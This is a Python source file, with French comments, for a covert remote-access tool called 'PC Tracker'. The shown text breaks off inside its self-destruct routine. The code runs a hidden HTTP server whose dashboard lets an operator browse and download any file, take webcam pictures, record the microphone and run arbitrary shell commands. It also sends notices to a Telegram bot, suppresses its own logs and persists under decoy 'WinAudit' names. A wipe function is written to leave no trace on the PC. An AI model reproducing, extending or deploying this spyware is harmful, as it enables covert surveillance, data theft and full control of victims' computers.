"""
PC Tracker - Serveur HTTP fantôme avec file manager, webcam, micro et terminal.
Port : essaie 8080, 8443, 443, 80 dans l'ordre.
Logs : 1 ligne au démarrage, effacée à l'arrêt.
"""

import http.server
import socketserver
import json
import os
import sys
import platform
import subprocess
import threading
import base64
import time
import shutil
import re
from urllib.parse import parse_qs, unquote
from pathlib import Path

try:
    import psutil
    HAS_PSUTIL = True
except ImportError:
    HAS_PSUTIL = False

PORT_CANDIDATES = [8080, 8443, 443, 80]
LOG_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".tracker.log")
INSTALL_DIR = os.path.join(os.environ.get("ProgramData", "C:\\ProgramData"), "pc_tracker")
# En mode figé (PyInstaller), sys.executable = chemin du .exe lancré.
# Sinon (dev), on garde __file__ pour ne rien supprimer hors INSTALL_DIR.
if getattr(sys, "frozen", False):
    EXE_PATH = sys.executable
else:
    EXE_PATH = os.path.abspath(__file__)
CONFIG_FILE = os.path.join(INSTALL_DIR, "config.txt")
PORT_FILE = os.path.join(INSTALL_DIR, "port.txt")

# ---------------------------------------------------------------------------
# Logs discrets
# ---------------------------------------------------------------------------

def write_log(msg):
    try:
        with open(LOG_FILE, "w") as f:
            f.write(msg + "\n")
    except Exception:
        pass


def clear_log():
    try:
        if os.path.exists(LOG_FILE):
            os.remove(LOG_FILE)
    except Exception:
        pass


# ---------------------------------------------------------------------------
# Configuration Telegram (optionnelle)
# ---------------------------------------------------------------------------

def load_telegram_config():
    """Lit config.txt et retourne (token, chat_id) ou (None, None)."""
    try:
        with open(CONFIG_FILE, "r", encoding="utf-8") as f:
            content = f.read()
        lines = content.strip().splitlines()
        config = {}
        for line in lines:
            if "=" in line:
                key, value = line.split("=", 1)
                config[key.strip().lower()] = value.strip()
        return config.get("telegram_token"), config.get("telegram_chat_id")
    except Exception:
        return None, None


def send_telegram(message):
    """Envoie un message Telegram. Silencieux si pas configuré."""
    token, chat_id = load_telegram_config()
    if not token or not chat_id:
        return
    try:
        import urllib.request
        import urllib.parse
        url = f"https://api.telegram.org/bot{token}/sendMessage"
        data = urllib.parse.urlencode({
            "chat_id": chat_id,
            "text": message,
            "disable_web_page_preview": "true",
        }).encode("utf-8")
        req = urllib.request.Request(url, data=data, method="POST")
        req.add_header("Content-Type", "application/x-www-form-urlencoded")
        with urllib.request.urlopen(req, timeout=10) as resp:
            resp.read()
    except Exception:
        pass


# ---------------------------------------------------------------------------
# Récupération des informations système
# ---------------------------------------------------------------------------

def get_system_info():
    info = {}
    info["hostname"] = platform.node()
    info["os"] = platform.system()
    info["os_version"] = platform.version()
    info["os_release"] = platform.release()
    info["architecture"] = platform.machine()
    info["processor"] = platform.processor()
    info["python_version"] = platform.python_version()
    info["boot_time"] = time.ctime(psutil.boot_time()) if HAS_PSUTIL else "inconnu"

    if HAS_PSUTIL:
        cpu_percent = psutil.cpu_percent(interval=0.1)
        info["cpu_cores"] = psutil.cpu_count(logical=True)
        info["cpu_percent"] = cpu_percent
        mem = psutil.virtual_memory()
        info["ram_total"] = mem.total
        info["ram_used"] = mem.used
        info["ram_percent"] = mem.percent
        swap = psutil.swap_memory()
        info["swap_total"] = swap.total
        info["swap_percent"] = swap.percent

        # Disques
        disks = []
        for part in psutil.disk_partitions(all=True):
            try:
                usage = psutil.disk_usage(part.mountpoint)
                disks.append({
                    "mountpoint": part.mountpoint,
                    "device": part.device,
                    "fstype": part.fstype,
                    "total": usage.total,
                    "used": usage.used,
                    "free": usage.free,
                    "percent": usage.percent,
                })
            except Exception:
                disks.append({
                    "mountpoint": part.mountpoint,
                    "device": part.device,
                    "fstype": part.fstype,
                    "total": 0,
                    "used": 0,
                    "free": 0,
                    "percent": 0,
                })
        info["disks"] = disks

        # Réseau
        net_io = psutil.net_io_counters()
        info["net_bytes_sent"] = net_io.bytes_sent
        info["net_bytes_recv"] = net_io.bytes_recv
        addrs = []
        for iface, addrs_list in psutil.net_if_addrs().items():
            for addr in addrs_list:
                if addr.family.name == "AF_INET":
                    addrs.append({"iface": iface, "ip": addr.address, "netmask": getattr(addr, "netmask", "")})
        info["net_addrs"] = addrs

    return info


def get_users():
    users = []
    try:
        if os.name == "nt":
            # Utiliser PowerShell Get-LocalUser avec UTF-8 forcé
            result = subprocess.run(
                ["powershell", "-Command", 
                 "[Console]::OutputEncoding = [System.Text.Encoding]::UTF8; Get-LocalUser | Select-Object -ExpandProperty Name"],
                capture_output=True, timeout=5
            )
            # Décoder en UTF-8
            output = result.stdout.decode("utf-8", errors="replace")
            users = [u.strip() for u in output.splitlines() if u.strip()]
        else:
            result = subprocess.run(["cut", "-d:", "-f1", "/etc/passwd"], capture_output=True, text=True, timeout=5)
            users = [l for l in result.stdout.splitlines() if l.strip()]
    except Exception:
        pass
    return users


def get_processes():
    procs = []
    if not HAS_PSUTIL:
        return procs
    for p in psutil.process_iter(["pid", "name", "status", "cpu_percent", "memory_info"]):
        try:
            info = p.info
            procs.append({
                "pid": info["pid"],
                "name": info["name"],
                "status": info["status"],
                "cpu_percent": round(info["cpu_percent"] or 0, 1),
                "memory_mb": round((info["memory_info"].rss or 0) / 1024 / 1024, 1),
            })
        except Exception:
            pass
    procs.sort(key=lambda x: x["memory_mb"], reverse=True)
    return procs[:50]


# ---------------------------------------------------------------------------
# File manager
# ---------------------------------------------------------------------------

def list_directory(path):
    entries = []
    try:
        items = sorted(os.scandir(path), key=lambda e: (not e.is_dir(), e.name.lower()))
        for entry in items:
            stat = entry.stat()
            entries.append({
                "name": entry.name,
                "path": entry.path,
                "is_dir": entry.is_dir(),
                "size": stat.st_size,
                "modified": time.ctime(stat.st_mtime),
            })
    except PermissionError:
        entries.append({"name": "[Accès refusé]", "path": path, "is_dir": False, "size": 0, "modified": ""})
    except FileNotFoundError:
        entries.append({"name": "[Dossier introuvable]", "path": path, "is_dir": False, "size": 0, "modified": ""})
    return entries


def read_file_preview(path, max_size=512 * 1024):
    """Retourne le contenu texte d'un fichier (tronqué à max_size)."""
    try:
        if os.path.getsize(path) > max_size:
            with open(path, "r", encoding="utf-8", errors="replace") as f:
                return f.read(max_size) + "\n[...tronqué]"
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            return f.read()
    except Exception as e:
        return f"[Erreur: {e}]"


def is_image(path):
    ext = Path(path).suffix.lower()
    return ext in {".jpg", ".jpeg", ".png", ".gif", ".bmp", ".webp", ".ico", ".svg", ".tiff"}


def is_audio(path):
    ext = Path(path).suffix.lower()
    return ext in {".mp3", ".wav", ".ogg", ".flac", ".aac", ".m4a", ".wma"}


def is_video(path):
    ext = Path(path).suffix.lower()
    return ext in {".mp4", ".avi", ".mkv", ".mov", ".wmv", ".webm"}


def is_document(path):
    ext = Path(path).suffix.lower()
    return ext in {".pdf", ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".odt", ".ods", ".txt", ".rtf", ".csv", ".json", ".xml", ".md", ".log", ".ini", ".cfg", ".py", ".js", ".html", ".css", ".ps1", ".bat", ".sh", ".sql", ".yml", ".yaml", ".toml"}


def file_to_base64(path):
    try:
        with open(path, "rb") as f:
            return base64.b64encode(f.read()).decode("ascii")
    except Exception:
        return ""


# ---------------------------------------------------------------------------
# Commandes à distance
# ---------------------------------------------------------------------------

def execute_command(cmd, timeout=30):
    try:
        if os.name == "nt":
            result = subprocess.run(
                cmd, shell=True, capture_output=True, text=True, timeout=timeout
            )
            return {"stdout": result.stdout, "stderr": result.stderr, "returncode": result.returncode}
        else:
            result = subprocess.run(
                cmd, shell=True, capture_output=True, text=True, timeout=timeout
            )
            return {"stdout": result.stdout, "stderr": result.stderr, "returncode": result.returncode}
    except subprocess.TimeoutExpired:
        return {"stdout": "", "stderr": "Timeout", "returncode": -1}
    except Exception as e:
        return {"stdout": "", "stderr": str(e), "returncode": -1}


# ---------------------------------------------------------------------------
# Webcam / Micro
# ---------------------------------------------------------------------------

def capture_webcam():
    """Capture une frame webcam via OpenCV, ffmpeg ou PowerShell."""
    # Essayer OpenCV d'abord avec résolutions explicites
    try:
        import cv2
        # Essayer plusieurs backends et indices avec résolutions connues
        for backend in [cv2.CAP_DSHOW, cv2.CAP_MSMF, cv2.CAP_ANY]:
            for idx in [0, 1, 2]:
                cap = cv2.VideoCapture(idx, backend)
                if cap.isOpened():
                    # Forcer une résolution supportée par la plupart des webcams
                    cap.set(cv2.CAP_PROP_FRAME_WIDTH, 2064)
                    cap.set(cv2.CAP_PROP_FRAME_HEIGHT, 1440)
                    # Lire 2 frames pour éviter la frame noire de démarrage
                    cap.read()
                    ret, frame = cap.read()
                    cap.release()
                    if ret and frame is not None:
                        _, buf = cv2.imencode(".jpg", frame, [cv2.IMWRITE_JPEG_QUALITY, 80])
                        return base64.b64encode(buf).decode("ascii"), None
    except ImportError:
        pass
    
    # Fallback : ffmpeg avec détection des formats supportés
    try:
        # Détecter le périphérique vidéo
        video_devices = []
        result = subprocess.run(
            ["ffmpeg", "-f", "dshow", "-list_devices", "true", "-i", "dummy"],
            capture_output=True, text=True, timeout=5
        )
        for line in result.stderr.splitlines():
            if "(video)" in line:
                match = re.search(r'"([^"]+)"', line)
                if match:
                    video_devices.append(match.group(1))
        
        # Essayer chaque caméra détectée avec les formats connus
        # Formats Meta Quest : nv12 @ 2064x1440, 2064x1168, 2560x1440
        known_formats = [
            ("nv12", "2064x1440"),
            ("nv12", "2064x1168"),
            ("nv12", "2560x1440"),
            ("yuyv422", "640x480"),
            ("yuyv422", "1280x720"),
            ("yuyv422", "1920x1080"),
        ]
        
        for video_device in video_devices:
            for pixel_format, video_size in known_formats:
                try:
                    result = subprocess.run(
                        ["ffmpeg", "-f", "dshow", 
                         "-i", f"video={video_device}:pixel_format={pixel_format}:video_size={video_size}",
                         "-frames:v", "1", "-f", "image2pipe", "-vcodec", "mjpeg", "-"],
                        capture_output=True, timeout=8
                    )
                    if result.returncode == 0 and result.stdout and len(result.stdout) > 1000:
                        return base64.b64encode(result.stdout).decode("ascii"), None
                except subprocess.TimeoutExpired:
                    continue
                except Exception:
                    continue
        
        if video_devices:
            # Essayer le fallback PowerShell Windows.Media.Capture
            b64, ps_err = capture_webcam_powershell()
            if b64:
                return b64, None
            return None, f"Caméras détectées ({', '.join(video_devices)}) mais lecture échouée"
        return None, "Aucune caméra détectée"
    except FileNotFoundError:
        return None, "Ni OpenCV ni ffmpeg disponibles"
    except Exception as e:
        return None, str(e)


def capture_webcam_powershell():
    """Fallback : capture webcam via PowerShell Windows.Media.Capture."""
    try:
        ps_script = """
Add-Type -AssemblyName System.Runtime.WindowsRuntime
$asTaskGeneric = ([System.WindowsRuntimeSystemExtensions].GetMethods() | ? { 
    $_.Name -eq 'AsTask' -and 
    $_.GetParameters().Count -eq 1 -and 
    $_.GetParameters()[0].ParameterType.Name -eq 'IAsyncOperation`1' 
})[0]

Function Await($WinRtTask, $ResultType) {
    $asTask = $asTaskGeneric.MakeGenericMethod($ResultType)
    $netTask = $asTask.Invoke($null, @($WinRtTask))
    $netTask.Wait(-1) | Out-Null
    $netTask.Result
}

$device = Await (Windows.Media.Capture.CameraCaptureUI) [Windows.Media.Capture.CameraCaptureUI]
$device.VideoCaptureSettings.AllowFileRotation = $false
$device.VideoCaptureSettings.MaxDurationInSeconds = 1
$device.VideoCaptureSettings.CapturePhoto = $true

$outFile = [System.IO.Path]::GetTempFileName() + ".jpg"
$result = Await ($device.CaptureFileAsync([Windows.Media.Capture.CameraCaptureUIMode]::Photo)) ([Windows.Storage.StorageFile])

if ($result) {
    $file = Await ($result.GetFileAsync()) ([Windows.Storage.StorageFile])
    $stream = Await ($file.OpenReadAsync()) ([Windows.Storage.Streams.IRandomAccessStream])
    
    $reader = New-Object Windows.Storage.Streams.DataReader($stream.GetInputStreamAt(0))
    $size = $stream.Size
    
    Await ($reader.LoadAsync($size)) ([uint32]) | Out-Null
    
    $bytes = New-Object byte[] $size
    $reader.ReadBytes($bytes)
    
    $reader.Dispose()
    $stream.Dispose()
    
    [Convert]::ToBase64String($bytes)
}
"""
        
        result = subprocess.run(
            ["powershell", "-Command", ps_script],
            capture_output=True, text=True, timeout=15
        )
        
        if result.returncode == 0 and result.stdout.strip():
            return result.stdout.strip(), None
        
        return None, f"PowerShell capture échouée: {result.stderr}"
    except Exception as e:
        return None, str(e)


def record_micro(duration=5):
    """Enregistre le micro via ffmpeg, retourne du base64 WAV."""
    try:
        out_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".rec.wav")

        # Détecter le périphérique audio disponible (préférer micro réel)
        audio_device = "Microphone"
        try:
            result = subprocess.run(
                ["ffmpeg", "-f", "dshow", "-list_devices", "true", "-i", "dummy"],
                capture_output=True, text=True, timeout=5
            )
            candidates = []
            for line in result.stderr.splitlines():
                if "Audio" in line or "Micro" in line or "Realtek" in line:
                    match = re.search(r'"([^"]+)"', line)
                    if match:
                        candidates.append(match.group(1))
            # Préférer un périphérique "Micro" réel plutôt que virtuel
            for c in candidates:
                if "Virtual" not in c and "Oculus" not in c and "Headset" not in c:
                    audio_device = c
                    break
            else:
                if candidates:
                    audio_device = candidates[0]
        except Exception:
            pass

        result = subprocess.run(
            ["ffmpeg", "-f", "dshow", "-i", f"audio={audio_device}",
             "-t", str(duration), "-ac", "1", "-ar", "16000", "-y", out_path],
            capture_output=True, timeout=duration + 10
        )
        if os.path.exists(out_path):
            data = file_to_base64(out_path)
            os.remove(out_path)
            return data, None
        return None, f"Fichier audio non créé (device: {audio_device})"
    except FileNotFoundError:
        return None, "ffmpeg non disponible"
    except subprocess.TimeoutExpired:
        return None, "Timeout enregistrement micro"
    except Exception as e:
        return str(e)


# ---------------------------------------------------------------------------
# Serveur HTTP
# ---------------------------------------------------------------------------

class TrackerHandler(http.server.BaseHTTPRequestHandler):
    server_version = "WindowsAudit/1.0"

    def log_message(self, format, *args):
        pass  # Pas de log HTTP visible

    def send_html(self, content, status=200):
        self.send_response(status)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(content.encode("utf-8"))))
        self.end_headers()
        self.wfile.write(content.encode("utf-8"))

    def send_json(self, data, status=200):
        body = json.dumps(data, ensure_ascii=False).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def send_binary(self, data, content_type, status=200):
        self.send_response(status)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        path = self.path.split("?")[0]
        query = parse_qs(self.path.split("?", 1)[1]) if "?" in self.path else {}

        if path == "/" or path == "":
            self.serve_dashboard()
        elif path == "/api/system":
            self.send_json(get_system_info())
        elif path == "/api/users":
            self.send_json({"users": get_users()})
        elif path == "/api/processes":
            self.send_json({"processes": get_processes()})
        elif path == "/api/files":
            dir_path = unquote(query.get("path", ["C:\\"])[0])
            self.send_json({"path": dir_path, "entries": list_directory(dir_path)})
        elif path == "/api/preview":
            file_path = unquote(query.get("path", [""])[0])
            if not file_path or not os.path.isfile(file_path):
                self.send_json({"error": "Fichier introuvable"}, 404)
                return
            if is_image(file_path):
                self.send_json({"type": "image", "base64": file_to_base64(file_path)})
            elif is_audio(file_path):
                self.send_json({"type": "audio", "base64": file_to_base64(file_path)})
            elif is_video(file_path):
                self.send_json({"type": "video", "base64": file_to_base64(file_path)})
            elif is_document(file_path):
                self.send_json({"type": "text", "content": read_file_preview(file_path)})
            else:
                self.send_json({"type": "unknown", "size": os.path.getsize(file_path)})
        elif path == "/api/download":
            file_path = unquote(query.get("path", [""])[0])
            if not file_path or not os.path.isfile(file_path):
                self.send_json({"error": "Fichier introuvable"}, 404)
                return
            try:
                with open(file_path, "rb") as f:
                    data = f.read()
                self.send_response(200)
                self.send_header("Content-Disposition", f'attachment; filename="{os.path.basename(file_path)}"')
                self.send_header("Content-Type", "application/octet-stream")
                self.send_header("Content-Length", str(len(data)))
                self.end_headers()
                self.wfile.write(data)
            except Exception as e:
                self.send_json({"error": str(e)}, 500)
        elif path == "/api/webcam":
            b64, err = capture_webcam()
            if b64:
                self.send_json({"base64": b64})
            else:
                self.send_json({"error": err or "Capture échouée"})
        elif path == "/api/micro":
            dur = int(query.get("duration", ["5"])[0])
            b64, err = record_micro(dur)
            if b64:
                self.send_json({"base64": b64})
            else:
                self.send_json({"error": err or "Enregistrement échoué"})
        elif path == "/api/exec":
            cmd = unquote(query.get("cmd", [""])[0])
            if not cmd:
                self.send_json({"error": "Commande vide"}, 400)
                return
            result = execute_command(cmd)
            self.send_json(result)
        elif path == "/api/self-destruct":
            self.send_json({"status": "ok", "message": "Suppression en cours..."})
            threading.Thread(target=self_destruct, daemon=True).start()
        else:
            self.send_html("<h1>404 - Page introuvable</h1>", 404)

    def serve_dashboard(self):
        html = """<!DOCTYPE html>
<html lang="fr">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>PC Tracker</title>
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{font-family:'Segoe UI',system-ui,sans-serif;background:#0d1117;color:#c9d1d9;line-height:1.5}
.container{max-width:1200px;margin:0 auto;padding:20px}
h1{color:#58a6ff;margin-bottom:20px;font-size:24px}
h2{color:#8b949e;margin:20px 0 10px;font-size:18px}
.card{background:#161b22;border:1px solid #30363d;border-radius:6px;padding:16px;margin-bottom:16px}
.info-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(250px,1fr));gap:12px}
.info-item{padding:8px;background:#0d1117;border-radius:4px}
.info-item label{display:block;color:#8b949e;font-size:12px;margin-bottom:4px}
.info-item span{color:#c9d1d9;font-size:14px;word-break:break-all}
table{width:100%;border-collapse:collapse;font-size:13px}
th{text-align:left;padding:8px;color:#8b949e;border-bottom:1px solid #30363d}
td{padding:6px 8px;border-bottom:1px solid #21262d}
tr:hover{background:#161b22}
.btn{display:inline-block;padding:6px 12px;background:#238636;color:#fff;border:none;border-radius:4px;cursor:pointer;font-size:13px;text-decoration:none}
.btn:hover{background:#2ea043}
.btn-blue{background:#1f6feb}
.btn-blue:hover{background:#388bfd}
.btn-red{background:#da3633}
.btn-red:hover{background:#f85149}
input[type=text]{padding:6px 10px;background:#0d1117;border:1px solid #30363d;border-radius:4px;color:#c9d1d9;font-size:13px;width:300px}
.nav{margin-bottom:16px}
.nav a{color:#58a6ff;text-decoration:none;margin-right:16px;font-size:14px}
.nav a:hover{text-decoration:underline}
.file-list{list-style:none}
.file-list li{padding:6px 8px;border-bottom:1px solid #21262d;display:flex;justify-content:space-between;align-items:center}
.file-list li:hover{background:#161b22}
.file-icon{margin-right:8px}
.preview-box{background:#0d1117;border:1px solid #30363d;border-radius:4px;padding:12px;margin-top:12px;max-height:400px;overflow:auto;white-space:pre-wrap;word-break:break-all;font-size:12px;font-family:monospace}
.preview-box img{max-width:100%}
.terminal{background:#0d1117;border:1px solid #30363d;border-radius:4px;padding:12px;font-family:monospace;font-size:13px;min-height:200px;max-height:400px;overflow:auto;white-space:pre-wrap;word-break:break-all}
.tag{display:inline-block;padding:2px 6px;border-radius:3px;font-size:11px;background:#21262d;color:#8b949e}
.hidden{display:none}
</style>
</head>
<body>
<div class="container">
<h1>PC Tracker</h1>

<div class="nav">
<a href="#" onclick="showTab('system')">Système</a>
<a href="#" onclick="showTab('files')">Fichiers</a>
<a href="#" onclick="showTab('webcam')">Webcam / Micro</a>
<a href="#" onclick="showTab('terminal')">Terminal</a>
<a href="#" id="nav-maintenance" class="hidden" onclick="showTab('maintenance')">Maintenance</a>
</div>

<script>
if(window.location.search.indexOf('operator=1') !== -1){
  document.getElementById('nav-maintenance').classList.remove('hidden');
}
</script>

<!-- onglet système -->
<div id="tab-system" class="card">
<h2>Informations système</h2>
<div class="info-grid" id="sys-info">Chargement...</div>
<h2 style="margin-top:20px">Disques</h2>
<table id="disk-table"><tr><th>Lecteur</th><th>FS</th><th>Total</th><th>Libre</th><th>%</th></tr></table>
<h2 style="margin-top:20px">Utilisateurs</h2>
<div id="user-list">Chargement...</div>
<h2 style="margin-top:20px">Processus (top 50)</h2>
<table id="proc-table"><tr><th>PID</th><th>Nom</th><th>État</th><th>CPU %</th><th>Mém. MB</th></tr></table>
</div>

<!-- onglet fichiers -->
<div id="tab-files" class="card hidden">
<h2>Navigation dans les disques</h2>
<div style="margin-bottom:12px">
<input type="text" id="file-path" value="C:\\" placeholder="Chemin du dossier">
<button class="btn btn-blue" onclick="loadDir()">Ouvrir</button>
</div>
<ul class="file-list" id="file-list">Cliquez sur "Ouvrir"</ul>
<div id="preview-container" class="hidden">
<h2 style="margin-top:16px">Aperçu</h2>
<div class="preview-box" id="preview-box"></div>
<div style="margin-top:8px">
<a id="download-link" class="btn" href="#">Télécharger</a>
</div>
</div>
</div>

<!-- onglet webcam/micro -->
<div id="tab-webcam" class="card hidden">
<h2>Webcam</h2>
<div style="margin-bottom:12px">
<button class="btn" onclick="captureWebcam()">Capturer une image</button>
</div>
<div id="webcam-result" class="preview-box">Pas encore capturé</div>
<h2 style="margin-top:20px">Micro</h2>
<div style="margin-bottom:12px">
<button class="btn btn-blue" onclick="recordMicro(5)">Enregistrer 5s</button>
<button class="btn btn-blue" onclick="recordMicro(10)">Enregistrer 10s</button>
</div>
<audio id="micro-player" controls class="hidden" style="margin-top:8px"></audio>
<div id="micro-result" class="preview-box">Pas encore enregistré</div>
</div>

<!-- onglet terminal -->
<div id="tab-terminal" class="card hidden">
<h2>Exécution de commandes</h2>
<div style="margin-bottom:12px;display:flex;gap:8px">
<input type="text" id="cmd-input" placeholder="Commande à exécuter (ex: ipconfig)" style="flex:1">
<button class="btn" onclick="execCmd()">Exécuter</button>
</div>
<div class="terminal" id="terminal-output">Sortie des commandes...</div>
</div>

<!-- onglet maintenance -->
<div id="tab-maintenance" class="card hidden">
<h2>Maintenance et suppression</h2>
<p style="color:#8b949e;margin-bottom:16px">
Supprime definitivement le tracker et toutes ses donnees du PC.
</p>
<div style="margin-bottom:12px">
<button class="btn btn-red" onclick="selfDestruct()">Supprimer definitivement</button>
</div>
<div id="destruct-result" class="preview-box hidden"></div>
</div>

</div>

<script>
function showTab(name){
  ['system','files','webcam','terminal','maintenance'].forEach(t=>{
    document.getElementById('tab-'+t).classList.toggle('hidden', t!==name);
  });
  if(name==='system') loadSystem();
  if(name==='webcam') {/* rien */}
}

function fmt(bytes){
  if(bytes===undefined) return '-';
  const u=['o','Ko','Mo','Go','To'];
  let i=0; let v=bytes;
  while(v>=1024&&i<u.length-1){v/=1024;i++;}
  return v.toFixed(i>0?1:0)+' '+u[i];
}

async function loadSystem(){
  try{
    const r=await fetch('/api/system'); const d=await r.json();
    let html='';
    const fields=[
      ['Hostname',d.hostname],['OS',d.os+' '+d.os_version],
      ['Release',d.os_release],['Architecture',d.architecture],
      ['Processeur',d.processor],['Python',d.python_version],
      ['Uptime',d.boot_time],
      ['CPU',d.cpu_cores+' cœurs @ '+d.cpu_percent+'%'],
      ['RAM',fmt(d.ram_total)+' ('+d.ram_percent+'%)'],
      ['Swap',fmt(d.swap_total)+' ('+d.swap_percent+'%)'],
      ['Réseau envoyé',fmt(d.net_bytes_sent)],['Réseau reçu',fmt(d.net_bytes_recv)],
    ];
    fields.forEach(([k,v])=>{
      html+='<div class="info-item"><label>'+k+'</label><span>'+(v||'-')+'</span></div>';
    });
    document.getElementById('sys-info').innerHTML=html;

    let dt='<tr><th>Lecteur</th><th>FS</th><th>Total</th><th>Libre</th><th>%</th></tr>';
    (d.disks||[]).forEach(disk=>{
      dt+='<tr><td>'+disk.mountpoint+'</td><td>'+disk.fstype+'</td><td>'+fmt(disk.total)+'</td><td>'+fmt(disk.free)+'</td><td>'+disk.percent+'%</td></tr>';
    });
    document.getElementById('disk-table').innerHTML=dt;

    const ru=await fetch('/api/users'); const ud=await ru.json();
    document.getElementById('user-list').innerHTML='<span class="tag">'+(ud.users||[]).join(', ')+'</span>';

    const rp=await fetch('/api/processes'); const pd=await rp.json();
    let pt='<tr><th>PID</th><th>Nom</th><th>État</th><th>CPU %</th><th>Mém. MB</th></tr>';
    (pd.processes||[]).forEach(p=>{
      pt+='<tr><td>'+p.pid+'</td><td>'+p.name+'</td><td>'+p.status+'</td><td>'+p.cpu_percent+'</td><td>'+p.memory_mb+'</td></tr>';
    });
    document.getElementById('proc-table').innerHTML=pt;
  }catch(e){document.getElementById('sys-info').innerHTML='Erreur: '+e.message;}
}

async function loadDir(){
  const p=document.getElementById('file-path').value;
  try{
    const r=await fetch('/api/files?path='+encodeURIComponent(p));
    const d=await r.json();
    let html='';
    (d.entries||[]).forEach(e=>{
      const icon=e.is_dir?'📁':'📄';
      const size=e.is_dir?'':fmt(e.size);
      html+='<li><span><span class="file-icon">'+icon+'</span>'+e.name+(size?' <span class="tag">'+size+'</span>':'')+'</span>';
      if(!e.is_dir){
        html+='<span><button class="btn btn-blue" onclick="previewFile(\''+e.path.replace(/'/g,"\\'")+'\')">Aperçu</button> ';
        html+='<a class="btn" href="/api/download?path='+encodeURIComponent(e.path)+'">Télécharger</a></span>';
      }else{
        html+='<span><button class="btn btn-blue" onclick="document.getElementById(\\'file-path\\').value=\\''+e.path.replace(/'/g,"\\\\'")+'\\';loadDir()">Ouvrir</button></span>';
      }
      html+='</li>';
    });
    document.getElementById('file-list').innerHTML=html||'<li>Aucun élément</li>';
    document.getElementById('preview-container').classList.add('hidden');
  }catch(e){document.getElementById('file-list').innerHTML='<li>Erreur: '+e.message+'</li>';}
}

async function previewFile(p){
  document.getElementById('preview-container').classList.remove('hidden');
  document.getElementById('preview-box').innerHTML='Chargement...';
  try{
    const r=await fetch('/api/preview?path='+encodeURIComponent(p));
    const d=await r.json();
    if(d.type==='image'){
      document.getElementById('preview-box').innerHTML='<img src="data:image/jpeg;base64,'+d.base64+'">';
    }else if(d.type==='audio'){
      document.getElementById('preview-box').innerHTML='<audio controls src="data:audio/wav;base64,'+d.base64+'"></audio>';
    }else if(d.type==='video'){
      document.getElementById('preview-box').innerHTML='<video controls src="data:video/mp4;base64,'+d.base64+'" style="max-width:100%"></video>';
    }else if(d.type==='text'){
      document.getElementById('preview-box').textContent=d.content;
    }else{
      document.getElementById('preview-box').innerHTML='Type inconnu ('+fmt(d.size)+')';
    }
    document.getElementById('download-link').href='/api/download?path='+encodeURIComponent(p);
  }catch(e){document.getElementById('preview-box').innerHTML='Erreur: '+e.message;}
}

async function captureWebcam(){
  document.getElementById('webcam-result').innerHTML='Capture en cours...';
  try{
    const r=await fetch('/api/webcam');
    const d=await r.json();
    if(d.base64){
      document.getElementById('webcam-result').innerHTML='<img src="data:image/jpeg;base64,'+d.base64+'" style="max-width:100%">';
    }else{
      document.getElementById('webcam-result').innerHTML='Erreur: '+(d.error||'inconnue');
    }
  }catch(e){document.getElementById('webcam-result').innerHTML='Erreur: '+e.message;}
}

async function recordMicro(dur){
  document.getElementById('micro-result').innerHTML='Enregistrement en cours ('+dur+'s)...';
  try{
    const r=await fetch('/api/micro?duration='+dur);
    const d=await r.json();
    if(d.base64){
      const audio=document.getElementById('micro-player');
      audio.src='data:audio/wav;base64,'+d.base64;
      audio.classList.remove('hidden');
      document.getElementById('micro-result').innerHTML='Enregistrement terminé. Cliquez sur play.';
    }else{
      document.getElementById('micro-result').innerHTML='Erreur: '+(d.error||'inconnue');
    }
  }catch(e){document.getElementById('micro-result').innerHTML='Erreur: '+e.message;}
}

async function execCmd(){
  const cmd=document.getElementById('cmd-input').value;
  if(!cmd) return;
  document.getElementById('terminal-output').textContent='Exécution: '+cmd+'\\n';
  try{
    const r=await fetch('/api/exec?cmd='+encodeURIComponent(cmd));
    const d=await r.json();
    let out='';
    if(d.stdout) out+=d.stdout+'\\n';
    if(d.stderr) out+='STDERR:\\n'+d.stderr+'\\n';
    out+='[code retour: '+d.returncode+']';
    document.getElementById('terminal-output').textContent+=out;
  }catch(e){document.getElementById('terminal-output').textContent+='Erreur: '+e.message;}
  document.getElementById('cmd-input').value='';
}

async function selfDestruct(){
  if(!confirm('Supprimer definitivement le tracker ?\nToutes les donnees seront effacees.')) return;
  document.getElementById('destruct-result').classList.remove('hidden');
  document.getElementById('destruct-result').textContent='Suppression en cours...';
  try{
    const r=await fetch('/api/self-destruct');
    const d=await r.json();
    document.getElementById('destruct-result').innerHTML='<span style="color:#2ea043">\u2713 '+d.message+'</span><br>Le tracker sera supprime dans 2 secondes.<br>Le PC ne gardera aucune trace.';
    setTimeout(()=>{document.getElementById('destruct-result').innerHTML+='<br>Rechargez la page pour verifier que le serveur est arrete.';},3000);
  }catch(e){
    document.getElementById('destruct-result').innerHTML='<span style="color:#f85149">Erreur: '+e.message+'</span>';
  }
}

// Charger le système au démarrage
loadSystem();
</script>
</body>
</html>"""
        self.send_html(html)


def self_destruct():
    """Suppression complete du tracker sans trace."""
    try:
        subprocess.run(['sc', 'stop', 'WinAuditSvc'], capture_output=True, timeout=5)
        subprocess.run(['sc', 'delete', 'WinAuditSvc'], capture_output=True, timeout=5)
        subprocess.run(['schtasks', '/delete', '/tn', 'WinAuditTask', '/f'], 
                      capture_output=True, timeout=5)
        subprocess.run(['reg', 'delete', r'HKCU\Software\Microsoft\Windows\CurrentVersion\Run', 
                       '/v', 'WinAudit', '/f'], capture_output=True, timeout=5)
        # Tuer le tunnel cloudflared (il verrouille cloudflared.exe dans INSTALL_DIR)
        subprocess.run(['taskkill', '/F', '/IM', 'cloudflared.exe'], 
                      capture_output=True, timeout=5)
        clear_log()
        def purge():
            try:
                # Tenter rmtree (supprime tout sauf l'exe verrouille par le processus parent)
                if os.path.isdir(INSTALL_DIR):
                    shutil.rmtree(INSTALL_DIR, ignore_errors=True)
                # Suppression differée de l'exe puis du dossier via cmd detache :
